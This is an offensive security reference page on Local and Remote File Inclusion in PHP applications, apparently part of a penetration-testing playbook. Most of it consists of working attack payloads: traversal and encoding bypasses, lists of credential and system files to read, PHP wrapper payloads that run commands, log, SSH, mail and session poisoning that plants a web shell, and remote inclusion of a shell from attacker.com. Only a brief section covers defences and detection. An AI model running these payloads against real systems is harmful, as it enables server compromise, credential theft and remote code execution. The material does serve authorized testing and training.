# File Inclusion (LFI / RFI)

> **OWASP Mapping:** WSTG-INPV-11 — Testing for Code Injection
> **OWASP Top 10:** A03:2021 — Injection
> **CWE:** CWE-98
> **Detection Risk:** High
> **Impact Risk:** Critical

---

## Strategic Overview

File inclusion vulnerabilities occur when an application dynamically includes files based on user-controllable input. Local File Inclusion (LFI) allows an attacker to include files already present on the server, while Remote File Inclusion (RFI) allows inclusion of files from external sources. Both can lead to sensitive data disclosure, source code leakage, and remote code execution.

LFI is significantly more common than RFI in modern applications because RFI requires specific configuration (PHP's `allow_url_include = On`), which is disabled by default since PHP 5.2. However, LFI remains prevalent because many applications construct file paths from user input — template engines, language selectors, page routers, and theme switchers are common vulnerable patterns.

The path from LFI to RCE is well-established through multiple techniques: log poisoning, PHP wrappers, session file inclusion, and /proc/self/environ injection. An LFI vulnerability should always be treated as a potential RCE vector.

## Technical Deep-Dive

### LFI Fundamentals

**Common vulnerable parameters:**

```
http://target.com/index.php?page=about
http://target.com/index.php?file=contact.php
http://target.com/index.php?template=default
http://target.com/index.php?include=header
http://target.com/index.php?lang=en
http://target.com/index.php?view=main
http://target.com/index.php?module=users
http://target.com/index.php?doc=readme
http://target.com/index.php?content=news
http://target.com/index.php?layout=standard
```

**Vulnerable code patterns (PHP):**

```php
// Direct inclusion
include($_GET['page']);

// With directory prefix
include("templates/" . $_GET['template']);

// With extension suffix
include($_GET['page'] . ".php");

// With both
include("lang/" . $_GET['lang'] . ".php");
```

### Path Traversal for LFI

**Basic traversal:**

```
# Linux
?page=../../../etc/passwd
?page=../../../etc/shadow
?page=../../../etc/hosts
?page=../../../proc/version

# Windows
?page=..\..\..\..\windows\win.ini
?page=..\..\..\..\windows\system32\drivers\etc\hosts
?page=..\..\..\..\boot.ini
```

**Traversal with filter bypass:**

```
# Double encoding
?page=%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd

# URL encoding
?page=%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd

# Unicode / UTF-8 encoding
?page=%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd

# Path truncation (PHP < 5.3, null byte)
?page=../../../etc/passwd%00
?page=../../../etc/passwd\0

# Double traversal (bypasses ../ stripping)
?page=....//....//....//etc/passwd
?page=..././..././..././etc/passwd

# Backslash variants (Windows)
?page=..\..\..\etc\passwd
?page=..%5c..%5c..%5cetc%5cpasswd

# Using absolute path (bypasses prefix)
?page=/etc/passwd
```

**Interesting files to target:**

```
# Linux
/etc/passwd
/etc/shadow
/etc/hosts
/etc/hostname
/etc/crontab
/etc/apache2/apache2.conf
/etc/nginx/nginx.conf
/etc/mysql/my.cnf
/proc/self/environ
/proc/self/cmdline
/proc/self/fd/[0-9]*
/var/log/apache2/access.log
/var/log/apache2/error.log
/var/log/nginx/access.log
/var/log/auth.log
/var/log/mail.log
/var/log/syslog
/home/[user]/.bash_history
/home/[user]/.ssh/id_rsa
/root/.bash_history

# Windows
C:\Windows\win.ini
C:\Windows\System32\drivers\etc\hosts
C:\inetpub\wwwroot\web.config
C:\Windows\debug\NetSetup.log
C:\Windows\System32\config\SAM
C:\xampp\apache\conf\httpd.conf
C:\xampp\php\php.ini

# Application-specific
/var/www/html/.env
/var/www/html/config.php
/var/www/html/wp-config.php
/var/www/html/configuration.php  (Joomla)
/var/www/html/.git/config
```

### PHP Wrapper Exploitation

PHP stream wrappers provide powerful LFI exploitation capabilities.

**php://filter — source code disclosure:**

```
# Read PHP source as base64 (avoids execution)
?page=php://filter/convert.base64-encode/resource=index
?page=php://filter/convert.base64-encode/resource=config
?page=php://filter/convert.base64-encode/resource=../config.php

# With directory prefix
?page=php://filter/convert.base64-encode/resource=../../../var/www/html/config.php

# ROT13 encoding
?page=php://filter/read=string.rot13/resource=config.php

# Chain multiple filters
?page=php://filter/convert.iconv.utf-8.utf-16/resource=config.php

# UTF-7 conversion (useful for bypassing certain filters)
?page=php://filter/convert.iconv.utf-8.utf-7/resource=config.php
```

**php://input — code execution via POST body:**

```
# Requires allow_url_include = On
GET ?page=php://input HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded

<?php system('id'); ?>
```

**data:// — inline code execution:**

```
# Requires allow_url_include = On
?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4=
# Base64 decodes to: <?php system($_GET['cmd']); ?>

?page=data://text/plain,<?php system('id'); ?>
```

**expect:// — direct command execution:**

```
# Requires expect extension (rare)
?page=expect://id
?page=expect://ls
```

**zip:// — include file from ZIP archive:**

```
# Upload a ZIP containing a PHP file, then include it
# 1. Create shell.php with PHP code
# 2. Zip it: zip shell.zip shell.php
# 3. Upload shell.zip
# 4. Include: ?page=zip:///var/www/uploads/shell.zip%23shell.php

# phar:// wrapper (similar concept)
?page=phar:///var/www/uploads/shell.phar/shell.php
```

### Log Poisoning for LFI to RCE

Inject PHP code into log files, then include the log file via LFI.

**Apache access log poisoning:**

```
# Step 1: Send request with PHP code in User-Agent
curl -A "<?php system(\$_GET['cmd']); ?>" http://target.com/

# Alternative: PHP code in Referer header
curl -H "Referer: <?php system(\$_GET['cmd']); ?>" http://target.com/

# Step 2: Include the access log
?page=../../../var/log/apache2/access.log&cmd=id
?page=../../../var/log/httpd/access_log&cmd=id

# Common log file paths:
# Apache: /var/log/apache2/access.log, /var/log/httpd/access_log
# Nginx: /var/log/nginx/access.log
# IIS: C:\inetpub\logs\LogFiles\W3SVC1\
```

**Nginx access log poisoning:**

```
# Same technique, different log path
curl -A "<?php system(\$_GET['cmd']); ?>" http://target.com/
?page=../../../var/log/nginx/access.log&cmd=id
```

**Mail log poisoning:**

```
# Send email with PHP code in subject/body
# Requires SMTP access
telnet target.com 25
HELO attacker
MAIL FROM:<attacker@evil.com>
RCPT TO:<www-data@target.com>
DATA
Subject: <?php system($_GET['cmd']); ?>
.
QUIT

# Include the mail log
?page=../../../var/log/mail.log&cmd=id
```

**SSH log poisoning:**

```
# Attempt SSH login with PHP code as username
ssh '<?php system($_GET["cmd"]); ?>'@target.com

# Include auth log
?page=../../../var/log/auth.log&cmd=id
```

### /proc/self/environ Exploitation

The /proc/self/environ file contains the current process's environment variables, including HTTP headers:

```
# Step 1: Include /proc/self/environ to verify it contains User-Agent
?page=../../../proc/self/environ

# Step 2: Send request with PHP code in User-Agent
# The environment variable HTTP_USER_AGENT will contain the code
GET ?page=../../../proc/self/environ&cmd=id HTTP/1.1
Host: target.com
User-Agent: <?php system($_GET['cmd']); ?>
```

### Session File Inclusion

PHP sessions are stored as files. If you can control session data, you can include the session file:

```
# Step 1: Set session data containing PHP code
# Find a parameter that gets stored in the session
POST /login HTTP/1.1
username=<?php system($_GET['cmd']); ?>&password=test

# Step 2: Include the session file
# Session files are typically in /tmp/sess_[SESSION_ID]
?page=../../../tmp/sess_abc123def456&cmd=id

# Common session file locations:
# /tmp/sess_[PHPSESSID]
# /var/lib/php/sessions/sess_[PHPSESSID]
# /var/lib/php5/sess_[PHPSESSID]
# C:\Windows\Temp\sess_[PHPSESSID]
```

### Remote File Inclusion (RFI)

RFI requires `allow_url_include = On` in PHP (disabled by default).

```
# Basic RFI
?page=http://attacker.com/shell.txt
# shell.txt contains: <?php system($_GET['cmd']); ?>

# Using null byte to strip appended extension (PHP < 5.3.4)
?page=http://attacker.com/shell.txt%00

# Using query string to discard appended extension
?page=http://attacker.com/shell.txt?

# Using hash to discard appended extension
?page=http://attacker.com/shell.txt#

# SMB share (Windows targets)
?page=\\attacker.com\share\shell.php
```

### Null Byte Injection (PHP < 5.3.4)

When the application appends an extension:

```php
// Code: include($_GET['page'] . ".php");

// Attack: null byte truncates the extension
?page=../../../etc/passwd%00
?page=../../../etc/passwd\0

// The null byte causes PHP to treat the string as ending at %00
// So it includes /etc/passwd instead of /etc/passwd.php
```

### LFI to Source Code Disclosure

```
# Using php://filter (most reliable)
?page=php://filter/convert.base64-encode/resource=index.php

# Decode the output
echo "PD9waHAKLy8gQ29uZmlnIGZpbGUK..." | base64 -d

# Read configuration files for credentials
?page=php://filter/convert.base64-encode/resource=config
?page=php://filter/convert.base64-encode/resource=../includes/db
?page=php://filter/convert.base64-encode/resource=../wp-config
```

### Automated LFI Exploitation

```bash
# LFI wordlist fuzzing with ffuf
ffuf -u "http://target.com/index.php?page=FUZZ" \
     -w /usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt \
     -mc 200 -fs 0

# Using dotdotpwn for traversal testing
dotdotpwn -m http-url -u "http://target.com/index.php?page=TRAVERSAL" \
          -k "root:" -b -q

# LFISuite — automated LFI exploitation
python lfi_suite.py
```

### Burp Suite Methodology

1. **Repeater for path traversal testing:** Manually iterate through traversal sequences (../, ....//), encodings, and wrapper schemes.
2. **Intruder for file path wordlists:** Load LFI path lists from SecLists and fuzz the vulnerable parameter. Filter by response size to identify successful inclusions.
3. **Scanner checks:** Burp Scanner tests for both LFI and path traversal automatically.
4. **Identify the inclusion type:** Determine if the application uses `include()`, `require()`, `file_get_contents()`, or `readfile()` — this affects which wrappers work.

## Detection & Mitigation Awareness

**Common defenses:**

- Input validation (allowlisting permitted file names)
- Stripping `../` sequences (bypassable with `....//` or encoding)
- Chroot or restricting the include path (`open_basedir` in PHP)
- Disabling dangerous PHP functions and wrappers
- WAF rules detecting traversal patterns
- `allow_url_include = Off` (prevents RFI)

**Detection indicators:**

- Path traversal sequences in URL parameters or POST data
- PHP wrapper URIs in parameters (php://, data://, expect://)
- Access to known sensitive file paths (/etc/passwd)
- Unusual log file access from web application
- Error messages revealing file inclusion failures

## Cross-References

- [Path Traversal](path-traversal.md) — directory traversal techniques applicable to LFI
- [Web Shell Deployment](../14-post-exploitation/web-shell-deployment.md) — using LFI-to-RCE for shell access
- [XXE Attacks](xxe.md) — XXE as alternative file reading technique

## References

- OWASP Testing Guide: WSTG-INPV-11
- PortSwigger Web Security Academy: File Path Traversal
- PayloadsAllTheThings LFI: https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/File%20Inclusion
- LFI CheatSheet: https://highon.coffee/blog/lfi-cheat-sheet/
- SecLists LFI Wordlists: https://github.com/danielmiessler/SecLists/tree/master/Fuzzing/LFI
